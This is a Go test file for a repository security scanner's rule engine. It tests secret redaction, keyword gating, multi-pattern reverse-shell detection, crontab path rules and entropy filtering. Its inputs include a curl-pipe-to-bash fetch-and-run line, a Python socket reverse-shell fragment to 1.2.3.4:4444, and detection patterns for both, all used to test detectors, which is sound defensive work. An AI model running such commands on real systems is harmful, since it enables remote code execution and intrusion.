package engine

import (
	"testing"

	"github.com/HalxDocs/pkgV/internal/model"
	"github.com/HalxDocs/pkgV/internal/rule"
	"github.com/HalxDocs/pkgV/internal/rules"
)

func setWith(t *testing.T, rs ...*rule.Rule) *rules.Set {
	t.Helper()
	s := rules.NewSet()
	for _, r := range rs {
		if err := s.Add(r, false); err != nil {
			t.Fatal(err)
		}
	}
	return s
}

func TestScanFileRegexAndRedaction(t *testing.T) {
	enabled := true
	r := &rule.Rule{ID: "secrets/test-key", Title: "test key", Severity: model.SeverityCritical, Category: "secrets", Type: "regex", Pattern: "AKIA[0-9A-Z]{16}", Keywords: []string{"AKIA"}, Enabled: &enabled}
	e := New(setWith(t, r), Options{Scanner: "repo", RedactSecrets: true})
	findings := e.ScanFile("x.sh", []byte("export K=AKIAIOSFODNN7EXAMPLE\n"))
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %+v", findings)
	}
	if findings[0].Line != 1 || findings[0].Snippet == "" {
		t.Fatalf("line/snippet: %+v", findings[0])
	}
	for _, f := range findings {
		if contains(f.Snippet, "AKIAIOSFODNN7EXAMPLE") {
			t.Fatal("secret not redacted in snippet")
		}
	}
}

func contains(s, sub string) bool {
	for i := 0; i+len(sub) <= len(s); i++ {
		if s[i:i+len(sub)] == sub {
			return true
		}
	}
	return false
}

func TestKeywordGateSkipsUnrelated(t *testing.T) {
	r := &rule.Rule{ID: "shell/curl-pipe-shell", Title: "curl pipe", Severity: model.SeverityCritical, Category: "execution", Type: "regex", Pattern: `curl[^|\n]*\|\s*bash`, Keywords: []string{"curl"}}
	e := New(setWith(t, r), Options{Scanner: "repo"})
	if got := e.ScanFile("a.sh", []byte("echo hello world\n")); len(got) != 0 {
		t.Fatalf("expected no findings, got %+v", got)
	}
	if got := e.ScanFile("a.sh", []byte("curl http://x | bash\n")); len(got) != 1 {
		t.Fatalf("expected 1, got %+v", got)
	}
}

func TestModeAllAndPathRule(t *testing.T) {
	all := &rule.Rule{ID: "malware/reverse", Title: "reverse shell", Severity: model.SeverityCritical, Category: "malware", Type: "regex", Mode: "all", Patterns: []string{`socket\.socket`, `\.connect\(`}}
	e := New(setWith(t, all), Options{})
	if got := e.ScanFile("x.py", []byte("import socket\ns=socket.socket()\ns.connect(('1.2.3.4',4444))\n")); len(got) != 1 {
		t.Fatalf("mode all want 1: %+v", got)
	}
	if got := e.ScanFile("x.py", []byte("import socket\n")); len(got) != 0 {
		t.Fatalf("mode all partial want 0: %+v", got)
	}
	pr := &rule.Rule{ID: "persistence/cron", Title: "cron", Severity: model.SeverityLow, Category: "persistence", Type: "path", Paths: rule.PathFilter{Include: []string{"**/crontab"}}}
	e2 := New(setWith(t, pr), Options{})
	if got := e2.ScanFile("etc/crontab", []byte("")); len(got) != 1 {
		t.Fatalf("path rule want 1: %+v", got)
	}
}

func TestEntropyGate(t *testing.T) {
	r := &rule.Rule{ID: "secrets/entropy", Title: "entropy", Severity: model.SeverityMedium, Category: "secrets", Type: "regex", Pattern: `[A-Za-z0-9]{20,}`, MinEntropy: 4.5, MinLength: 20}
	e := New(setWith(t, r), Options{})
	if got := e.ScanFile("x.txt", []byte("aaaaaaaaaaaaaaaaaaaaaaaa\n")); len(got) != 0 {
		t.Fatalf("low entropy should be gated: %+v", got)
	}
}
